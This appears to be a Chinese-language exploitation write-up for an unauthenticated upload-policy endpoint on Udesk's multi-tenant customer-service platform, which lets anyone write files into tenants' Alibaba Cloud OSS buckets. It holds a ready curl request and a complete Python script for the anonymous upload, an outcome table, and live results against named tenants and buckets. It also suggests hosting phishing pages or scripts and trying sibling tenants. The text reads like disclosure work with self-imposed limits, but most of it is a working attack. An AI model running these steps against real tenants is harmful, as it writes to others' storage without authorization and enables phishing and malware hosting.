# Udesk 白标客服租户 /spa1/file_upload_policy 零凭据签发阿里云 OSS PostObject 策略 → 匿名写入租户 bucket

## 一、原理

Udesk 白标客服（udeskglobal.com 多租户，租户名即域名首段）的访客端 SPA 在上传聊天附件前，先向
`GET /spa1/file_upload_policy` 索要一份「一次上传授权」。该接口**不校验任何身份**（无 Cookie / Token / Origin / UA 要求），直接返回：

- `accessid`：阿里云 AccessKeyId
- `bucket` / `host`：目标桶与其 region 端点
- `policy`：base64 的 PostObject policy，conditions 已钉死 `bucket` + `key` + `content-length-range 1..104857600` + `x-oss-object-acl=private`
- `signature`：对应的签名
- `dir`：本次授权的目录前缀（`<marking>/tid<租户号>/`）
- `key`：**服务端改写后的对象键** —— `<marking>/tid<租户号>/<你给的文件名去扩展名>_<秒级ts>_<毫秒ts>_<6hex>.<ext>`，扩展名取自 key 参数
- `signed_url`：该对象约 8 小时的预签名读 URL
- `code`：1000（成功语义）

拿这几个字段向桶端点发一次标准 OSS PostObject（multipart/form-data）即可真实写入对象，随后用 `signed_url` 取回。

风险本质：**把写权限的签发点暴露给匿名者**。策略本身把 bucket/key/ACL/大小都钉死了，所以不是「桶公开可写」，
而是「任何人都能领到一份只对自己那个 key 有效的写票」，且可无限次领取。

多租户平台性质：同一平台至少两个独立租户、两个不同 bucket/region 均复现（`s9-cs-pub`@eu-central-1、
`s5-cs-pub-std`@ap-southeast-1），说明缺陷在 Udesk 平台侧代码而非某一租户配置；命中一个租户即可按同法横向试同族租户域。

## 二、前置条件

1. 目标租户客服域可达，**有两种主机形态，先判型**：
   - 裸租户域：`https://<tenant>.udeskglobal.com`（实测 `ekbit.udeskglobal.com` 属此类）
   - 带部署号子域：`https://<tenant>.s<N>.udeskglobal.com`（实测 `tebbit.s9.udeskglobal.com`）
   - 判错的回显：`{"code":2002,"code_message":"子域名无效"}`（如把裸域租户套成 `.s9.`）或 404/302。
   - 确认基线的旁证：`GET https://<tenant>.<域>/im_client/chat.html` → 200，内联引用
     `static-ud.udeskglobal.com/im_client/overseas.*.js`，即该租户的访客 SPA。
2. 公网即可，无需账号 / Cookie / Token / Origin / 特殊 UA。
3. 目标桶 region 端点外网可直连（如 `s9-cs-pub.oss-eu-central-1.aliyuncs.com`、
   `s5-cs-pub-std.oss-ap-southeast-1.aliyuncs.com`）。
4. 本机有系统代理 / TUN 时必须 `--noproxy '*'`（requests 设 `trust_env=False`），否则易拿代理页造成假 200 / 假 403。
5. 频控：单租户约 `400r/m`（响应头 `X-Udesk-RateLimit-Url: GET_/spa1/file_upload_policy`、
   `X-Udesk-RateLimit-Rate: 400r/m(tenant)`），不要批量刷策略。
6. 边界：只写 1~2 个极小自证对象，不批量、不写业务目录，记录 ETag/request-id 即收手。策略无 DeleteObject 权限，
   写进去的自证对象无法匿名删除，内容要无害。

## 三、复现步骤

### 1) 零凭据取策略

```bash
curl -sS --noproxy '*' -D - \
  'https://<tenant>.udeskglobal.com/spa1/file_upload_policy?marking=client.chat_upload&key=probe.txt' \
  | tee policy.json
```

期望 `200` + 约 0.9KB JSON：

```json
{"accessid":"<AKID>","bucket":"<bucket>","x-oss-object-acl":"private",
 "host":"https://<bucket>.oss-<region>.aliyuncs.com",
 "policy":"<b64>","signature":"<sig>",
 "dir":"chat_upload/tid<NN>/",
 "expire":<unix>,
 "key":"chat_upload/tid<NN>/probe_<ts>_<ts>_<hex>.txt",
 "signed_url":"...&Expires=<unix>&Signature=...",
 "code":1000}
```

### 2) 解 policy 核对条件

```bash
jq -r .policy policy.json | base64 -d | python3 -m json.tool
```

判据：conditions 必须包含
`["content-length-range",1,104857600]`、`{"x-oss-object-acl":"private"}`、`{"bucket":"<bucket>"}`、`{"key":"<与响应 key 完全一致>"}`。
**必须用响应里的 key**（服务端改写过的），不能用自己传的 `probe.txt`。

### 3) PostObject 写入（脚本）

```python
#!/usr/bin/env python3
# oss_roundtrip.py  --noproxy 语义: trust_env=False
import json, sys, os, hashlib, requests

BASE = sys.argv[1] if len(sys.argv) > 1 else 'https://<tenant>.udeskglobal.com'
NAME = sys.argv[2] if len(sys.argv) > 2 else 'probe.txt'
DATA = (sys.argv[3] if len(sys.argv) > 3 else 'upload-probe').encode()

s = requests.Session()
s.trust_env = False                       # 关键：绕开系统代理/TUN

pol = s.get(BASE + '/spa1/file_upload_policy',
            params={'marking': 'client.chat_upload', 'key': NAME}, timeout=20).json()
print(json.dumps({k: pol[k] for k in ('bucket', 'host', 'key')}, ensure_ascii=False))

files = {
    'key':              (None, pol['key']),
    'policy':           (None, pol['policy']),
    'OSSAccessKeyId':   (None, pol['accessid']),
    'signature':        (None, pol['signature']),
    'x-oss-object-acl': (None, 'private'),
    'file':             (os.path.basename(NAME), DATA, 'application/octet-stream'),
}
r = s.post(pol['host'] + '/', files=files, timeout=30)
print('POST', r.status_code, 'ETag', r.headers.get('ETag'),
      'reqid', r.headers.get('x-oss-request-id'))

g = requests.get(pol['signed_url'], timeout=30)
print('GET signed_url', g.status_code, len(g.content),
      hashlib.sha256(g.content).hexdigest() == hashlib.sha256(DATA).hexdigest())
```

期望：`POST 204` + `ETag` + `x-oss-request-id`；`GET signed_url 200 ... True`。

### 4) 判据表

| 现象 | 含义 |
|---|---|
| GET policy `200` + `accessid/bucket/host/policy/signature/key/signed_url/code=1000` | 零凭据签发成立 |
| policy 解码含 `content-length-range 1..104857600` + `x-oss-object-acl=private` | 授权的可用边界（≤100MB、ACL 私有） |
| POST `204` + `ETag: "..."` | 写入成功（OSS PostObject 成功码就是 204 空体） |
| GET `signed_url` 200 且 sha256 与本地一致 | 端到端闭环成立 |
| 无签名 GET 裸 URL → `403 AccessDenied`「You do not have read permission on this object.」`EC 0003-00000005` | 桶非公开读，读回只能走 signed_url（说明写成功不是靠桶公开） |
| POST `403 SignatureDoesNotMatch` | signature 被改 / 复制时被截断 |
| POST `403 Policy Condition failed ["eq","$key",…]` | key 与 policy 钉的值不一致（最常见：用了自己传的原文件名） |
| POST `403 Policy Condition failed ["eq","$x-oss-object-acl","private"]` | 漏传 `x-oss-object-acl=private` |
| POST `400 EntityTooSmall`（MinSizeAllowed=1） | 0 字节 |
| POST `403`/`400` content-length-range | 超过 100MB |
| GET signed_url `403` + 过期文案 | 预签名过期（约 8h），重新领一份 |
| `{"code":2002,"code_message":"子域名无效"}` | 租户主机形态猜错，换裸域 / `s<N>` 子域 |

## 四、影响与边界

- 任何匿名者可**无限次签发**（受 400r/m 频控），向租户桶的 `chat_upload/tid<NN>/` 目录写入 ≤100MB 任意内容；
  扩展名由 key 参数决定（`.txt/.html/.svg/.js`），可托管钓鱼页、恶意脚本、违法内容，并拿到 8 小时有效的可读 URL（分享出去即可访问）。
- 写入面是对象存储静态内容：**无服务端解析、无代码执行**；ACL 固定 `private`，默认不能公开裸读，读回依赖 signed_url。
- 同租户很可能还能换 `marking`（如其它业务分区前缀）拿到别的目录写权限 —— 换 marking 前先确认业务影响。
- 策略只授权该 key 的 PostObject，**无 DeleteObject 权限**，写入的自证对象无法匿名删除，务必只写无害内容。
- 常见升级判断：能否控制扩展名为 `.svg`/`.html` 并被客服端/后台以同源方式渲染 → 再评估 output encoding validation/钓鱼落地，
  但本链只证明存储写入。

## 五、失败时的常见原因

- 拿到的是 HTML/代理页：没加 `--noproxy '*'`，或 requests 没设 `trust_env = False`（该族主机经代理常见假 200）。
- `403 Policy Condition failed`：`key` 用了传入原名、漏 `x-oss-object-acl`、或改动了 policy 里任一字段（policy 是签死的）。
- `403 SignatureDoesNotMatch`：复制 signature 时带换行/空格或截尾。
- `400 EntityTooSmall`：文件 0 字节（策略下限 1 字节）。
- 接口 404 / 302 / `code 2002 子域名无效`：租户主机形态写错（裸域 vs `.s<N>.`）；或该租户未开放访客上传。
- 复用旧 `policy.json`：每份策略一次性且有时效，重取即可。
- 只拿到签发、POST 一直 403：核对是否用了响应里的 key，以及 `host` 是否照抄（不同租户桶 region 不同）。

## 六、本次实测参数（复核用）

### 实例一（task#20）

- 入口：`https://tebbit.s9.udeskglobal.com/spa1/file_upload_policy?marking=client.chat_upload&key=<name.ext>`
- 桶 / 端点：`s9-cs-pub` @ `s9-cs-pub.oss-eu-central-1.aliyuncs.com`
- accessid：`LTAI5t6y…<REDACTED>`（同一租户每次签发返回同一枚 AKID，已脱敏，复测以实时响应为准）
- 结果：probe.txt(83B) → `204` ETag `BC6C8BCFA310C58C97905F6549368893` / reqid `6AFDBA3BBA970F3632BFC76D`；
  probe.html(72B) → `204` ETag `522AB00370FFEBB16EF74363A3C6248F`；两者 signed_url 取回 200，sha256 与本地逐字节一致。
- 阴性：无签名裸读 `403 AccessDenied(EC 0003-00000005)`；signature 篡改 → `SignatureDoesNotMatch`；换 key → `Policy Condition failed`
  （`["eq","$key",…]`）；漏 ACL → `Policy Condition failed`；0 字节 → `400 EntityTooSmall`。

### 实例二（task#15，不同租户 / 不同 bucket+region）

- 入口：`https://<tenant>.udeskglobal.com/spa1/file_upload_policy?marking=client.chat_upload&key=<name.txt>`
  （该租户为**裸租户域**，套 `.s9.` 子域返回 `{"code":2002,"code_message":"子域名无效"}`）
- 桶 / 端点：`s5-cs-pub-std` @ `s5-cs-pub-std.oss-ap-southeast-1.aliyuncs.com`；`dir` = `chat_upload/tid1326/`
- accessid：`LTAI5t6y…<REDACTED>`
- 结果：policy 解码 `conditions=[["content-length-range",1,104857600],{"x-oss-object-acl":"private"},{"bucket":"s5-cs-pub-std"},{"key":"<同 key>"}]`；
  PostObject → `204 No Content` ETag `DE0A88E985182D41B9DAD2C74D362685` /
  `x-oss-request-id 6AFDBBE8669A4C3839545787` / `x-oss-server-time 37`；
  signed_url 取回 `200` / 53B / text/plain，sha256 `e709465de72809ddf2b6665daf48853d39c8df58cd170bc192bfab8504c3b2c3` 与本地一致。
- 阴性：无签名裸 GET 同 key → `403 AccessDenied`「You do not have read permission on this object.」`EC 0003-00000005`。
- 租户绑定旁证：`GET /im_client/chat.html` → `200`/1569B，加载 `static-ud.udeskglobal.com/im_client/overseas.*.js`。